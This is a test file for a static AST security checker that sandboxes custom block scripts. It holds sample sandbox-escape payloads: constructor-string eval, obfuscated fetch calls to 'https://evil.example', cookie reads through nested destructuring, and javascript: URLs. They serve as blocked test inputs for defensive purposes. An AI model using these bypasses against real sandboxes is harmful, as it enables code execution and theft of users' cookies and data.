/**
 * `script.mjs` AST 静态安全检查器测试（ADR-0093 / D-281）。
 */
import { describe, expect, it } from 'vitest';

import {
  MAX_CUSTOM_BLOCK_SCRIPT_BYTES,
  validateCustomBlockScript,
} from '../../../packages/templates/src/index.js';

function expectAllowed(source: string): void {
  const result = validateCustomBlockScript(source);
  expect(result.ok, result.ok ? '' : JSON.stringify(result.violations)).toBe(true);
}

function expectBlocked(source: string | Uint8Array, expectedReason: string): void {
  const result = validateCustomBlockScript(source);
  expect(result.ok).toBe(false);
  if (result.ok) {
    return;
  }
  const reasons = result.violations.map((item) => item.reason);
  expect(reasons, `expected ${expectedReason}, got ${JSON.stringify(result.violations)}`).toContain(
    expectedReason,
  );
}

describe('validateCustomBlockScript', () => {
  it('allows safe DOM interactions such as FAQ accordion toggle with cleanup', () => {
    expectAllowed(`
      export function init({ root, params, signal, reducedMotion }) {
        const items = [...root.querySelectorAll('[data-faq-item]')];
        for (const item of items) {
          const trigger = item.querySelector('button[aria-expanded]');
          const panel = item.querySelector('[data-faq-panel]');
          if (!trigger || !panel) continue;
          trigger.addEventListener('click', () => {
            const expanded = trigger.getAttribute('aria-expanded') === 'true';
            const next = !expanded;
            trigger.setAttribute('aria-expanded', String(next));
            panel.hidden = !next;
            item.dataset.open = next ? 'true' : 'false';
          }, { signal });
        }
        if (reducedMotion || params?.compact) {
          root.dataset.motion = 'reduced';
        }
        return () => {
          root.removeAttribute('data-motion');
        };
      }
    `);

    expectAllowed(`
      export async function init({ root }) {
        const details = root.querySelector('details');
        if (details) details.open = true;
      }
    `);

    expectAllowed(`
      export const init = ({ root, inputs }) => {
        if (inputs?.title) root.dataset.ready = '1';
      };
    `);
  });

  it('rejects all forbidden network APIs', () => {
    expectBlocked(
      `export function init() { fetch('https://example.com'); }`,
      'script-forbidden-network',
    );
    expectBlocked(
      `export function init() { return new XMLHttpRequest(); }`,
      'script-forbidden-network',
    );
    expectBlocked(
      `export function init() { return new WebSocket('wss://example.com'); }`,
      'script-forbidden-network',
    );
    expectBlocked(
      `export function init() { return new EventSource('/sse'); }`,
      'script-forbidden-network',
    );
    expectBlocked(
      `export function init() { navigator.sendBeacon('/log', '1'); }`,
      'script-forbidden-network',
    );
  });

  it('rejects eval, Function constructor, prototype constructor escape, and string timers', () => {
    expectBlocked(`export function init() { eval('1 + 1'); }`, 'script-forbidden-eval');
    expectBlocked(
      `export function init() { return new Function('return 1'); }`,
      'script-forbidden-eval',
    );
    expectBlocked(
      `export function init() { return Function('return 1')(); }`,
      'script-forbidden-eval',
    );
    expectBlocked(
      `export function init() { setTimeout('alert(1)', 10); }`,
      'script-forbidden-eval',
    );
    expectBlocked(
      `export function init() { setInterval('void 0', 100); }`,
      'script-forbidden-eval',
    );
    expectBlocked(
      `export function init() { return ({}).constructor.constructor('return 1')(); }`,
      'script-forbidden-eval',
    );
    expectBlocked(
      `export function init() { return Reflect.construct(Function, ['return 1']); }`,
      'script-forbidden-eval',
    );
  });

  it('rejects high-risk DOM APIs, cross-page navigation, and storage access', () => {
    expectBlocked(`export function init() { document.write('<p>x</p>'); }`, 'script-forbidden-dom');
    expectBlocked(
      `export function init() { document.writeln('<p>x</p>'); }`,
      'script-forbidden-dom',
    );
    expectBlocked(
      `export function init() { window.open('https://example.com'); }`,
      'script-forbidden-dom',
    );
    expectBlocked(
      `export function init() { open('https://example.com'); }`,
      'script-forbidden-dom',
    );
    expectBlocked(
      `export function init({ root }) { root.innerHTML = '<b>hi</b>'; }`,
      'script-forbidden-dom',
    );
    expectBlocked(
      `export function init({ root }) { root.outerHTML = '<b>hi</b>'; }`,
      'script-forbidden-dom',
    );
    expectBlocked(
      `export function init({ root }) { root.insertAdjacentHTML('beforeend', '<b>hi</b>'); }`,
      'script-forbidden-dom',
    );
    expectBlocked(`export function init() { return document.cookie; }`, 'script-forbidden-storage');
    expectBlocked(
      `export function init() { localStorage.setItem('a', 'b'); }`,
      'script-forbidden-storage',
    );
    expectBlocked(
      `export function init() { sessionStorage.getItem('a'); }`,
      'script-forbidden-storage',
    );
    expectBlocked(
      `export function init() { indexedDB.open('db', 1); }`,
      'script-forbidden-storage',
    );
  });

  it('rejects module imports, re-exports, dynamic import(), require(), and import.meta', () => {
    expectBlocked(
      `import foo from './other.mjs'; export function init() { foo(); }`,
      'script-import-forbidden',
    );
    expectBlocked(
      `export { something } from './other.mjs'; export function init() {}`,
      'script-import-forbidden',
    );
    expectBlocked(
      `export function init() { return import('./other.mjs'); }`,
      'script-import-forbidden',
    );
    expectBlocked(
      `export function init() { return require('node:fs'); }`,
      'script-import-forbidden',
    );
  });

  it('rejects bracket, concatenation, destructuring, dynamic key, and alias bypasses', () => {
    expectBlocked(
      `export function init() { return window['fetch']('/x'); }`,
      'script-forbidden-network',
    );
    expectBlocked(
      `export function init() { return globalThis['ev' + 'al']('1+1'); }`,
      'script-forbidden-eval',
    );
    expectBlocked(
      `export function init() { const { fetch: f } = window; return f('/x'); }`,
      'script-forbidden-network',
    );
    expectBlocked(
      `export function init({ params }) { const k = params.key; return window[k]; }`,
      'script-dynamic-global-access',
    );
    expectBlocked(
      `export function init() { const w = window; return w; }`,
      'script-dynamic-global-access',
    );
    expectBlocked(
      `export function init() { return globalThis.localStorage.getItem('k'); }`,
      'script-forbidden-storage',
    );
  });

  it('rejects oversized files, invalid UTF-8, syntax errors, and missing/extra exports', () => {
    const oversized = `export function init() {}\n// ${'a'.repeat(MAX_CUSTOM_BLOCK_SCRIPT_BYTES)}`;
    expectBlocked(oversized, 'script-too-large');

    const badUtf8 = new Uint8Array([0xff, 0xfe, 0x00, 0x01]);
    expectBlocked(badUtf8, 'script-invalid-utf8');

    expectBlocked(`export function init( {`, 'script-syntax-error');
    expectBlocked(`export function helper() {}`, 'script-missing-init');
    expectBlocked(`export default function init() {}`, 'script-missing-init');
  });

  it('rejects BUG-009 alias, destructuring, template-key, reflection, bind, timer, and assignment bypasses', () => {
    expectBlocked(
      `export function init() { const s = window.self; return s['fe' + 'tch']('/x'); }`,
      'script-forbidden-network',
    );
    expectBlocked(
      `export function init({ root }) { const w = root.ownerDocument.defaultView; return w; }`,
      'script-forbidden-dom',
    );
    expectBlocked(
      `export function init() { let f; ({ fetch: f } = window); return f('/x'); }`,
      'script-forbidden-network',
    );
    expectBlocked(
      `export function init() { const part = 'tch'; return ({})[\`fe\${part}\`]; }`,
      'script-dynamic-global-access',
    );
    expectBlocked(`export function init() { return new DOMParser(); }`, 'script-forbidden-api');
    expectBlocked(
      `export function init() { return Reflect.get({}, 'a'); }`,
      'script-forbidden-api',
    );
    expectBlocked(`export function init() { return new Proxy({}, {}); }`, 'script-forbidden-api');
    expectBlocked(`export function init() { return new Image(); }`, 'script-forbidden-api');
    expectBlocked(`export function init() { return new Audio(); }`, 'script-forbidden-api');
    expectBlocked(
      `export function init() { return Object.getOwnPropertyDescriptor({}, 'a'); }`,
      'script-dynamic-global-access',
    );
    expectBlocked(
      `export function init() { return Object.getPrototypeOf({}); }`,
      'script-dynamic-global-access',
    );
    expectBlocked(
      `export function init() { return Object.entries(window); }`,
      'script-dynamic-global-access',
    );
    expectBlocked(
      `export function init({ root }) { const fn = root.setAttribute.bind(root); return fn; }`,
      'script-forbidden-dom',
    );
    expectBlocked(`export function init() { setTimeout(123, 10); }`, 'script-forbidden-eval');
    expectBlocked(
      `export function init({ root }) { root.onclick = () => {}; }`,
      'script-forbidden-dom',
    );
    expectBlocked(
      `export function init({ root }) { const a = root.querySelector('a'); a.href = 'javascript:alert(1)'; }`,
      'script-forbidden-dom',
    );
    // 安全模式保持放行
    expect(
      validateCustomBlockScript(`export function init({ root, inputs }) {
        const items = Array.isArray(inputs.items) ? inputs.items : [];
        const first = items[0];
        const btn = document.createElement('button');
        btn.setAttribute('aria-expanded', 'false');
        setTimeout(() => { btn.textContent = String(first ?? ''); }, 10);
        root.appendChild(btn);
      }`).ok,
    ).toBe(true);
  });

  it('rejects B-1 AST sandbox bypasses (function bracket, defaultView/self destructuring, nested DOM destructuring, timer aliasing, logical assignments)', () => {
    const bypasses = [
      // 1. Dynamic bracket access on arbitrary function value (join-folded & runtime dynamic)
      `export function init() { const f = () => {}; const k = ['con','structor'].join(''); f[k]('return fetch')()('https://evil.example'); }`,
      `export function init({ params }) { const f = () => {}; return f[params.k]('return 1')(); }`,
      `export function init({ params }) { const f = () => {}; const F = f[params.k]; return F('return 1')(); }`,
      // 2. Destructuring defaultView off document, string-key self off window, passing window.self
      `export function init() { const { defaultView: w } = document; w[['e','v','a','l'].join('')]('1'); }`,
      `export function init() { const { "self": w } = window; w[['f','e','t','c','h'].join('')]('https://evil.example'); }`,
      `export function init() { const run = (g) => g[['f','e','t','c','h'].join('')]('https://evil.example'); run(window.self); }`,
      // 3. Nested destructuring off DOM/document receivers (declaration & assignment)
      `export function init({ root }) { const { ownerDocument: { "cookie": c } } = root; return c; }`,
      `export function init({ root }) { const { ownerDocument: { defaultView: { "fetch": f } } } = root; return f('https://evil.example'); }`,
      `export function init({ root }) { let c; ({ ownerDocument: { cookie: c } } = root); return c; }`,
      // 4. Aliasing setTimeout / setInterval before calling with string
      `export function init() { const st = window.setTimeout; st('alert(1)', 0); }`,
      `export function init() { const si = window.setInterval; si('alert(1)', 0); }`,
      `export function init() { const st = setTimeout; st('alert(1)', 0); }`,
      // 5. Logical / compound assignments to DOM properties
      `export function init({ root }) { root.onclick ??= () => {}; }`,
      `export function init({ root }) { const a = root.querySelector('a'); a.href ||= 'javascript:alert(1)'; }`,
      `export function init({ root }) { root.innerHTML += '<b>x</b>'; }`,
    ];

    for (const source of bypasses) {
      const result = validateCustomBlockScript(source);
      expect(result.ok, source).toBe(false);
    }

    // Legitimate array indexing and direct function-callback timers remain allowed
    expectAllowed(`export function init({ root, inputs }) {
      const items = Array.isArray(inputs.items) ? inputs.items : [];
      for (let i = 0; i < items.length; i += 1) {
        const entry = items[i];
        root.dataset.last = String(entry ?? '');
      }
      const tick = () => { root.dataset.tick = '1'; };
      setTimeout(tick, 10);
      window.setTimeout(() => { root.dataset.done = '1'; }, 20);
      window.setInterval(tick, 100);
    }`);
  });
});
